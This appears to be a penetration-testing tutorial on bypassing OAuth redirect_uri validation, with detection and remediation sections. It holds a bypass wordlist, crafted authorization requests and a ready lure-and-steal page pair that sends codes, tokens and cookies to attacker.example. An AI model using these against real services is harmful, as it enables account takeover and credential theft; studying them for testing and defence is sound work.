# OAuth Redirect URI Attacks

The `redirect_uri` is the browser-delivery address for an OAuth authorization response, so any weakness in how the authorization server matches it hands an attacker the victim's authorization `code` or access token by simple navigation.

> [!warning] Authorized use only
> Every technique below sends a real victim's browser to an attacker-controlled origin carrying live credentials. Only run these against systems you own or hold explicit written authorization to test. Redirect-URI probing is *loud* — it appears in authorization-server audit logs under a named `client_id` — so agree the scope, the `client_id`s and the callback domains with the client before you start.

---

## Overview

In the authorization-code and implicit grants, the authorization server (AS) finishes by sending an HTTP redirect to the browser. The `redirect_uri` request parameter decides where that redirect points. The AS is the *only* control preventing that address from being attacker-controlled — the browser will obediently navigate wherever the `Location` header says, credentials attached.

RFC 6749 §3.1.2.2 and §3.1.2.3 require the AS to compare the supplied `redirect_uri` against values registered for that client. RFC 9700 §4.1 ("Insufficient Redirection URI Validation") is blunt about what happens when the comparison is done with patterns instead of equality: "Several successful attacks exploiting flaws in the pattern-matching implementation or concrete configurations have been observed in the wild." RFC 9700 §4.1.3 therefore requires **exact** matching — RFC 3986 §6.2.1 Simple String Comparison — with the sole exception of loopback ports for native apps (RFC 8252 §7.3).

This note is the browser-side exploitation path: crafting the authorization URL, getting the victim to open it, catching the credential on your own host, and turning it into a session. The authorization-server side — registration policy, matcher implementation, per-client allow-lists, and the grant mechanics themselves — is covered in OAuth 2.0 Attacks and OAuth 2.0 Flows in the API course; do not re-derive grant sequences here.

---

## How It Works

### The three matching models

| Model | AS behaviour | Exploitability |
|---|---|---|
| Exact match | Byte-for-byte equality against a registered string | Safe. Only fails if the registered value itself is dangerous (open redirector, wildcard host, `http://localhost` on a web client). |
| Pattern / wildcard | `https://*.client.example/*`, or a regex | Fails on wildcard-scope confusion, subdomain takeover, and regex metacharacter handling |
| Prefix / substring / "starts with" | `supplied.startswith(registered)` or `registered in supplied` | Trivially bypassed — the attacker appends or wraps |

### Why the credential is exposed at all

The response is *front-channel*: it travels through the user agent, not over a back channel between client and AS. Two consequences drive every attack in this note:

1. **The code lands in a query string** (`?code=…`), so it is visible to whichever origin the browser lands on, ends up in that origin's server logs, and is exposed to `Referer` — see [[OAuth-Token-Leakage]].
2. **Fragments survive redirects.** RFC 9110 §17.11 says a user agent reattaches the fragment of the original URL to the target of a redirect *if the `Location` header contains no fragment of its own*. RFC 9700 §4.1.2 builds an attack on exactly this: an implicit-grant `#access_token=…` follows the victim through an open redirector on the allow-listed host and out to the attacker, defeating even a narrow `https://client.example/cb?*` pattern.

### Where validation is supposed to happen twice

RFC 6749 §4.1.3 requires the client to repeat `redirect_uri` in the token request and the AS to compare it with the value used in the authorization request. An AS that skips this second comparison can be attacked even when the first one is sound: a code obtained with one `redirect_uri` gets redeemed while claiming another.

---

## Finding It

### 1. Locate the endpoints

Authorization-server metadata is standardised: RFC 8414 for plain OAuth, OpenID Connect Discovery 1.0 for OIDC.

```bash
# OIDC discovery — issuer + authorization/token endpoints + supported response modes
curl -s https://idp.example.com/.well-known/openid-configuration | python3 -m json.tool

# Plain OAuth 2.0 (RFC 8414); some deployments also serve the issuer-suffixed form
curl -s https://idp.example.com/.well-known/oauth-authorization-server | python3 -m json.tool
```

Note `response_types_supported`, `response_modes_supported`, `code_challenge_methods_supported` and `require_pushed_authorization_requests` — each one narrows or widens the attack surface below.

### 2. Harvest `client_id` values

`client_id` is a public identifier, not a secret. Read it out of the login button's href, the SPA bundle, or a mobile app's resources.

```bash
# Pull every authorize URL out of a JS bundle
curl -s https://client.example/static/main.js \
  | grep -oE 'https://[a-z0-9.\-]+/(oauth2?/)?(v[0-9]+/)?authorize[^"'"'"']*' \
  | sort -u
```

See [[Analyzing-JavaScript-Files]] for the wider bundle-mining workflow.

### 3. Differential-test the matcher

Send the same authorization request with only `redirect_uri` varied and classify the response. Three outcomes matter, and they are distinguishable *before* any user interaction:

| AS response | Meaning |
|---|---|
| `400` / `invalid_request` / error page naming `redirect_uri` | Rejected by the matcher — this is the good case |
| `302` to the *error* page or to a registered URI with `error=invalid_request` | Rejected, but the AS is willing to redirect — check *where* |
| `200` consent/login page, or `302` straight to your value | **Accepted** — the matcher let it through |

```bash
AUTHZ='https://idp.example.com/oauth2/authorize'
CID='client-id-123'

while read -r RU; do
  # -G turns every --data-urlencode into a query parameter; %{redirect_url}
  # shows where a 302 actually points, which is the answer we care about.
  read -r STATUS LOC < <(curl -s -o /dev/null \
      -w '%{http_code} %{redirect_url}\n' -G "$AUTHZ" \
      --data-urlencode "response_type=code" \
      --data-urlencode "client_id=${CID}" \
      --data-urlencode "scope=openid profile" \
      --data-urlencode "state=probe1" \
      --data-urlencode "redirect_uri=${RU}")
  printf '%-52s %s  %s\n' "$RU" "$STATUS" "${LOC:0:60}"
done <<'LIST'
https://client.example/cb
https://client.example/cb/
https://client.example/cb/../../oauth/redirect
https://client.example/cb.attacker.example/
https://client.example.attacker.example/cb
https://attacker.example/.client.example/cb
https://client.example@attacker.example/cb
https://attacker.example\@client.example/cb
https://client.example/cb?next=https://attacker.example
https://client.example/cb#@attacker.example
http://client.example/cb
LIST
```

Do the same sweep in Burp Intruder against a captured authorization request with `redirect_uri` marked as the single payload position — see [[SSO-Testing-Tooling]].

### 4. Read the registration surface

If the AS supports RFC 7591 dynamic client registration and it is open, register your *own* client with `redirect_uris` you control, then check whether the resource server or the RP will honour tokens minted for it. That path is authorization-server-side and is developed in the API course; here it matters only as a way to obtain a working `client_id` for browser testing.

---

## Exploitation

### Pattern 1 — prefix / "starts with" matching

The AS checks `supplied.startswith("https://client.example/cb")`. Anything appended is accepted.

```http
GET /oauth2/authorize?response_type=code&client_id=client-id-123&redirect_uri=https%3A%2F%2Fclient.example%2Fcb.attacker.example%2Fsteal&scope=openid+profile&state=probe1 HTTP/1.1
Host: idp.example.com
User-Agent: Mozilla/5.0
```

```http
HTTP/1.1 302 Found
Location: https://client.example/cb.attacker.example/steal?code=SplxlOBeZQQYbYS6WxSbIA&state=probe1
Cache-Control: no-store
```

If `client.example` is a wildcard DNS zone, or if `cb.attacker.example` is registrable as a host under a wildcard pattern, the credential lands on the attacker's server. The same bug with the registered value `https://client.example` (no path) accepts `https://client.example.attacker.example/` outright.

### Pattern 2 — userinfo abuse against a string-prefix check

`https://client.example@attacker.example/cb` *starts with* `https://client.example`, but every URL parser — WHATWG (all browsers) and RFC 3986 alike — reads `client.example` as userinfo and `attacker.example` as the host.

```http
GET /oauth2/authorize?response_type=code&client_id=client-id-123&redirect_uri=https%3A%2F%2Fclient.example%40attacker.example%2Fcb&scope=openid&state=probe2 HTTP/1.1
Host: idp.example.com
```

```http
HTTP/1.1 302 Found
Location: https://client.example@attacker.example/cb?code=SplxlOBeZQQYbYS6WxSbIA&state=probe2
```

Variants worth trying when a plain `@` is filtered: `https://client.example:@attacker.example/cb`, `https://client.example%40attacker.example/cb` (double-decode bugs), and `https://client.example%2523@attacker.example/cb`.

### Pattern 3 — parser differential on the backslash

Browsers implement the WHATWG URL Standard, which treats `\` as equivalent to `/` for special schemes. Most server-side libraries implement RFC 3986, which does not. The disagreement is exploitable and easy to confirm on your own machine:

```bash
python3 -c "
from urllib.parse import urlparse
print('urllib  ->', urlparse('https://attacker.example\\\\@client.example/cb').hostname)"
node -e "console.log('WHATWG  ->', new URL('https://attacker.example\\\\@client.example/cb').host)"
```

```text
urllib  -> client.example
WHATWG  -> attacker.example
```

An AS whose allow-list check extracts the host with `urllib.parse` (or any RFC 3986 parser) sees `client.example` and permits the request; the victim's browser resolves the same string to `attacker.example` and delivers the code there.

```http
GET /oauth2/authorize?response_type=code&client_id=client-id-123&redirect_uri=https%3A%2F%2Fattacker.example%5C%40client.example%2Fcb&scope=openid&state=probe3 HTTP/1.1
Host: idp.example.com
```

> [!note]
> Percent-encoding the backslash as `%5C` **collapses** the differential — both parsers then agree on `client.example`. The raw `\` byte (or `%5C` only in the query, not the authority) is what splits them. Test both forms; only one will work.

### Pattern 4 — path traversal inside an allow-listed path

Registered value `https://client.example/oauth/cb`, matcher does a prefix check on the path, browser normalises `../` before sending (WHATWG URL Standard, path state).

```http
GET /oauth2/authorize?response_type=code&client_id=client-id-123&redirect_uri=https%3A%2F%2Fclient.example%2Foauth%2Fcb%2F..%2F..%2Fprofile%2Favatar&scope=openid&state=probe4 HTTP/1.1
Host: idp.example.com
```

The AS's matcher sees a string beginning with the registered prefix; the browser navigates to `https://client.example/profile/avatar?code=…`. That is not yet an attacker origin — it becomes one when the reached path renders attacker-controlled content, reflects into an XSS sink, or is itself a redirector. Chain with [[Client-Side-Path-Traversal]] and [[Cross-Site-Scripting(XSS)]].

### Pattern 5 — open redirector on the allow-listed host (the RFC 9700 §4.1.2 attack)

This is the highest-value pattern because it defeats narrow, correctly-implemented wildcard matching. Prerequisite: the client hosts a redirector under a path the pattern covers, e.g. `https://client.example/cb?next=…`.

**Code grant.** The code arrives in the query string, the redirector forwards the whole thing:

```http
GET /oauth2/authorize?response_type=code&client_id=client-id-123&redirect_uri=https%3A%2F%2Fclient.example%2Fcb%3Fnext%3Dhttps%253A%252F%252Fattacker.example%252Fsteal&scope=openid&state=probe5 HTTP/1.1
Host: idp.example.com
```

**Implicit grant / `response_mode=fragment`.** Here the fragment is not in the `Location` header at all — the browser reattaches it:

```http
HTTP/1.1 302 Found
Location: https://client.example/cb?next=https%3A%2F%2Fattacker.example%2Fsteal#access_token=eyJhbGciOi...&token_type=Bearer&expires_in=3600&state=probe5
```

```http
GET /cb?next=https%3A%2F%2Fattacker.example%2Fsteal HTTP/1.1
Host: client.example
```

```http
HTTP/1.1 303 See Other
Location: https://attacker.example/steal
```

Because that final `Location` has **no fragment of its own**, the user agent carries `#access_token=…` across (RFC 9110 §17.11) and requests `https://attacker.example/steal#access_token=…`. The fragment never reaches the attacker's *server*, so the landing page must read it in JavaScript. See [[Unvalidated-Redirects-and-Forwards]] and [[Open-Redirect-Exploitation]] for finding the redirector in the first place.

### Pattern 6 — wildcard host plus subdomain takeover

RFC 9700 §4.1 notes that even a *correctly* interpreted `https://*.client.example/*` fails if an attacker can stand up a host in that zone — a dangling CNAME to a decommissioned SaaS tenant being the classic route. Enumerate the zone, then check for takeover candidates:

```bash
subfinder -d client.example -silent | httpx -silent -status-code -cname -title
```

See subfinder and httpx-Usage-Guide. Any takeover in the zone converts a "safe" wildcard registration into full code theft with no matcher bug at all.

### Pattern 7 — `redirect_uri` session poisoning (Michael Stepankin, 2021)

Every pattern above attacks the string comparison at `/authorize`. This one skips the matcher
entirely by attacking *how the validated value gets carried forward*. RFC 6749 §4.1.1 describes
parameter validation, user authentication, and consent as one step, but implementations split it
into several HTTP round trips (`/authorize` → `/login` → `/confirm_access`), and the spec says
nothing about how state survives between them. Three common choices exist: re-pass every
parameter at each hop (with possibly-inconsistent validation each time), mint an opaque
`interaction_id`, or — the risky one — stash the whole authorization request object in the
user's **session**. Session storage is the one that "cause[s] race condition problems [when]
multiple authorization requests [are] sent simultaneously [for the] same user," per Stepankin.

**Black-box tell.** Complete a normal consent flow and inspect the POST from the consent page.
If its body carries no parameters identifying which client was authorized, the server is reading
that fact purely from session state — a candidate for this class.

**CVE-2021-27582 — MITREid Connect, mass-assignment into the pending authorization request.**
`AuthorizationEndpoint` validates `client_id`, `redirect_uri` and `scope` correctly at
`/authorize`, then forwards internally to `/oauth/confirm_access`. That controller binds its
`AuthorizationRequest` as a Spring `@ModelAttribute` backed by `@SessionAttributes` — so Spring's
autobinder populates the object's fields straight from whatever query parameters the *next*
request supplies, and the session is already primed just by having visited `/authorize` once
(the victim need not click anything). The exploit is two links:

```text
1) https://idp.example.com/authorize?client_id=<trusted>&response_type=code&scope=openid
     &prompt=consent&redirect_uri=https://trusted.example.com/redirect

2) https://idp.example.com/oauth/confirm_access?client_id=<trusted>&response_type=code
     &prompt=consent&scope=openid&redirectUri=https://attacker.example/steal_code
```

The casing is deliberate: `redirect_uri` is the OAuth wire parameter (already validated by step
1); `redirectUri` matches the Java field name `AuthorizationRequest.redirectUri` and binds
straight to it during mass assignment — a second, unvalidated write to the same field the
matcher already approved. The victim sees the trusted client's name on the consent screen,
approves, and the code is delivered to the attacker's URI instead. `prompt=consent` forces the
screen to reappear even for a client the user already approved, so a "consent already granted,
skip straight to redirect" fast path does not close this off.

**Where dynamic registration fits.** The same article's other major finding — using RFC 7591
dynamic client registration's `jwks_uri` / `sector_identifier_uri` / `request_uris` fields as
server-to-server SSRF sinks against the authorization server itself — is authorization-server
infrastructure, not a browser-redirected `redirect_uri` bypass, and is developed in the API
course alongside the rest of the AS-internals material referenced in [Finding It](#4-read-the-registration-surface)
above.

### The complete attacker page

Delivery is a plain navigation — no CORS, no framing, nothing the RP can refuse. This page opens the authorization request, and its `/steal` endpoint captures both the query-string `code` and the fragment-borne tokens.

```html
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="referrer" content="no-referrer">
  <title>Session expired — please re-authenticate</title>
</head>
<body>
  <p>Re-establishing your secure session&hellip;</p>

  <script>
    // Authorization request pointing at an attacker-controlled redirect_uri.
    const AS       = "https://idp.example.com/oauth2/authorize";
    const params   = new URLSearchParams({
      response_type: "code",
      client_id:     "client-id-123",
      redirect_uri:  "https://client.example@attacker.example/steal",
      scope:         "openid profile email",
      state:         "s-" + Math.random().toString(36).slice(2)
    });
    location.replace(AS + "?" + params.toString());
  </script>
</body>
</html>
```

`https://attacker.example/steal` — this page runs *after* the credential arrives and must exfiltrate the fragment, which the HTTP request alone does not carry:

```html
<!DOCTYPE html>
<html lang="en">
<head><meta charset="utf-8"><title>Signing you in</title></head>
<body>
  <p>One moment&hellip;</p>
  <script>
    // Query string (authorization code) is already in the server log.
    // The fragment (implicit-grant tokens) is not — ship it explicitly.
    const payload = {
      href:     location.href,
      search:   location.search,
      fragment: location.hash,
      referrer: document.referrer,
      cookies:  document.cookie
    };
    navigator.sendBeacon("https://attacker.example/collect",
                         new Blob([JSON.stringify(payload)],
                                  {type: "application/json"}));

    // Bounce the victim into the real client so the flow looks like it worked.
    setTimeout(() => location.replace("https://client.example/"), 400);
  </script>
</body>
</html>
```

A minimal collector, adequate for a proof of concept:

```bash
mkdir -p /tmp/oauth-catch && cd /tmp/oauth-catch
python3 -m http.server 8080 --bind 127.0.0.1
# then front it with a TLS-terminating reverse proxy on attacker.example;
# every ?code=... lands in the access log, every fragment arrives at /collect
```

### Turning a stolen code into a session

For a **public** client the code is redeemable directly (subject to PKCE — see below):

```http
POST /oauth2/token HTTP/1.1
Host: idp.example.com
Content-Type: application/x-www-form-urlencoded

grant_type=authorization_code&code=SplxlOBeZQQYbYS6WxSbIA&client_id=client-id-123&redirect_uri=https%3A%2F%2Fclient.example%40attacker.example%2Fcb
```

```http
HTTP/1.1 200 OK
Content-Type: application/json
Cache-Control: no-store

{"access_token":"eyJhbGciOi...","token_type":"Bearer","expires_in":3600,
 "scope":"openid profile email","id_token":"eyJhbGciOi..."}
```

For a **confidential** client you cannot authenticate at the token endpoint. The route is then to inject the stolen code into the *legitimate* client's callback so it does the exchange for you and binds the resulting identity to your session — authorization code injection, RFC 9700 §4.5, developed in [[OAuth-State-CSRF-and-Account-Linking]].

If the flow used PKCE (RFC 7636) and the AS enforces it, the stolen code is inert without the `code_verifier`. Test whether that enforcement is real by omitting `code_challenge` from the authorization request and then redeeming with no `code_verifier` — the PKCE downgrade of RFC 9700 §4.8. The authorization-server behaviour behind that test is the API course's material.

---

## Impact

| Outcome | Precondition | Severity |
|---|---|---|
| Authorization code delivered to attacker origin | Matcher accepts an attacker-reachable URI; public client or code-injection path | Critical — full account takeover at the RP |
| Access token delivered to attacker origin | Implicit grant / `response_mode=fragment` plus attacker-reachable URI | Critical — direct API access at granted scope, no exchange needed |
| Code exfiltrated through an allow-listed open redirector | Correct wildcard matching but a redirector under the pattern | High — bypasses "we validate the redirect URI" defence |
| Token theft via wildcard host + subdomain takeover | `*.client.example` registration, dangling DNS | High — no matcher bug required |
| Consent-screen phishing with a legitimate AS origin | Any accepted third-party `redirect_uri` | Medium–High — the URL bar shows the real IdP |
| Silent takeover with no user interaction | All of the above *and* prior consent already recorded (auto-approve) | Critical — one click on any link is enough |

Scope determines blast radius: a code carrying `scope=openid email` yields identity spoofing at the RP, while `scope=…mail.read` or an admin scope yields the victim's data directly from the resource server.

---

## Detection

Defenders can see every one of these attempts, because the authorization endpoint is the choke point.

- **Log every rejected `redirect_uri`** with `client_id`, source IP and User-Agent. A burst of rejections against one `client_id` is a matcher sweep — the wordlist in *Finding It* is what it looks like on the wire.
- **Alert on any accepted `redirect_uri` that is not byte-identical to a registered string.** Under exact matching this alert should never fire; if it does, the matcher regressed or a registration changed.
- **Treat changes to a client's `redirect_uris` array as a security event** with an owner and a four-eyes approval. An attacker-added callback on a legitimate client is quiet and durable.
- **Flag `@`, raw `\`, `%5C`, `%40` and `%2F%2F` in the authority portion** of a submitted `redirect_uri` — none has a legitimate use. Normalise with the *same* parser the browser will use before comparing.
- **On the RP, log any callback response whose `Location` points off-origin** while `code` or `state` is present. That is RFC 9700 §4.1.2 in flight.
- **Correlate code issuance with redemption.** RFC 6749 §4.1.2 requires single-use codes; alert and revoke on the second attempt, which is exactly the race between attacker and legitimate client. A redemption from an ASN unrelated to the authorization request is equally suspect.
- **Monitor DNS in any zone named by a wildcard registration** for new hosts and dangling CNAMEs.

---

## Remediation

- **Exact string matching, no exceptions.** RFC 9700 §4.1.3 mandates RFC 3986 §6.2.1 Simple String Comparison against a pre-registered list. Drop wildcard, prefix, suffix and regex matchers entirely. The one carve-out is a native app's loopback redirect, where RFC 8252 §7.3 requires the port to vary — allow the variable port and nothing else.
- **Compare the `redirect_uri` again at the token endpoint** (RFC 6749 §4.1.3) and reject if it differs from the one used to obtain the code.
- **Never host an open redirector on a registered callback origin.** RFC 9700 §4.1.3: "Web servers on which redirection URIs are hosted MUST NOT expose open redirectors." Allow-list internal paths; see [[Unvalidated-Redirects-and-Forwards]].
- **Kill fragment reattachment.** Append a bare `#_` to the `Location` value on any redirect issued from a callback origin. RFC 9700 §4.1.3 gives this explicitly: a `Location` that already carries a fragment stops the browser reattaching the original one, closing the implicit-grant exfiltration in Pattern 5.
- **Use the authorization code grant with PKCE and stop issuing tokens from the authorization endpoint.** RFC 9700 §2.1.2 states the implicit grant SHOULD NOT be used; with no token in the fragment, Patterns 5's payoff drops from "access token" to "a code the attacker cannot redeem".
- **Enforce PKCE server-side, per client, `S256` only.** Reject `plain`, and reject a token request with no `code_verifier` for any client that has ever sent a `code_challenge`. Advertise support via RFC 8414 metadata so clients can require it (RFC 9700 §4.7.1, §4.8).
- **Adopt Pushed Authorization Requests (RFC 9126) or JAR (RFC 9101)**, which move the parameters out of the browser-controlled URL; RFC 9700 §4.1.3 permits relaxing further redirect checks once request integrity is verified. Return the issuer in the response (RFC 9207 `iss`) and have clients verify it.
- **Avoid wildcard DNS, audit for dangling records** in any registered zone, and **require explicit re-consent** for a `redirect_uri` not previously seen for that user rather than auto-approving on prior consent.

---

## References

- RFC 6749 — *The OAuth 2.0 Authorization Framework*, §3.1.2 (Redirection Endpoint), §4.1.2 (single-use codes), §4.1.3 (token request), §10.6 (Authorization Code Redirection URI Manipulation). <https://www.rfc-editor.org/rfc/rfc6749>
- RFC 9700 (BCP 240, January 2025) — *Best Current Practice for OAuth 2.0 Security*, §2.1 (Protecting Redirect-Based Flows), §4.1 (Insufficient Redirection URI Validation), §4.1.2 (implicit grant + open redirector), §4.1.3 (Countermeasures), §4.5 (Authorization Code Injection), §4.8 (PKCE Downgrade). <https://www.rfc-editor.org/rfc/rfc9700>
- RFC 3986 §6.2.1 — *URI Comparison: Simple String Comparison*. <https://www.rfc-editor.org/rfc/rfc3986#section-6.2.1>
- RFC 9110 §17.11 — *HTTP Semantics*, fragment reattachment on redirects. <https://www.rfc-editor.org/rfc/rfc9110#section-17.11>
- RFC 8252 §7.3 — *OAuth 2.0 for Native Apps*, loopback interface redirection. <https://www.rfc-editor.org/rfc/rfc8252#section-7.3>
- RFC 8414 — *OAuth 2.0 Authorization Server Metadata*; RFC 9126 — *Pushed Authorization Requests*; RFC 9101 — *JWT-Secured Authorization Request (JAR)*; RFC 9207 — *Authorization Server Issuer Identification* (March 2022).
- WHATWG URL Standard — special-scheme authority parsing, backslash handling and path normalisation. <https://url.spec.whatwg.org/>
- OpenID Connect Discovery 1.0, OpenID Foundation — `/.well-known/openid-configuration`. <https://openid.net/specs/openid-connect-discovery-1_0.html>
- Michael Stepankin, *Hidden OAuth Attack Vectors*, PortSwigger Research, 24 March 2021 — dynamic client registration SSRF, `redirect_uri` session poisoning (CVE-2021-27582), WebFinger LDAP injection. <https://portswigger.net/research/hidden-oauth-attack-vectors>
- [NVD — CVE-2021-27582](https://nvd.nist.gov/vuln/detail/CVE-2021-27582) (MITREid Connect mass-assignment session poisoning)

---

## Related

- [[OAuth-SAML-and-SSO-Attacks]] — the module hub covering OAuth, OIDC and SAML browser attacks together.
- [[OAuth-Token-Leakage]] — where the credential goes once it is in a URL: Referer, history, logs, `postMessage`.
- [[OAuth-State-CSRF-and-Account-Linking]] — injecting a stolen or attacker-owned code into a victim's session.
- [[OIDC-ID-Token-Attacks]] — forging the identity assertion once the redirect lands where you want it.
- [[SSO-Testing-Tooling]] — Burp configuration and extensions for driving these probes at scale.
- [[Unvalidated-Redirects-and-Forwards]] — the open-redirect primitive that Pattern 5 depends on.
- [[Open-Redirect-Exploitation]] — finding and weaponising redirectors on the allow-listed host.
- [[Client-Side-Path-Traversal]] — turning a normalised `../` in the redirect into a controllable landing page.
- [[Same-Origin-Policy]] — why a fragment must be read by attacker JavaScript rather than by the attacker's server.
- OAuth 2.0 Flows — grant-type mechanics and PKCE, owned by the API course.
- OAuth 2.0 Attacks — the authorization-server-side view of the same weaknesses.
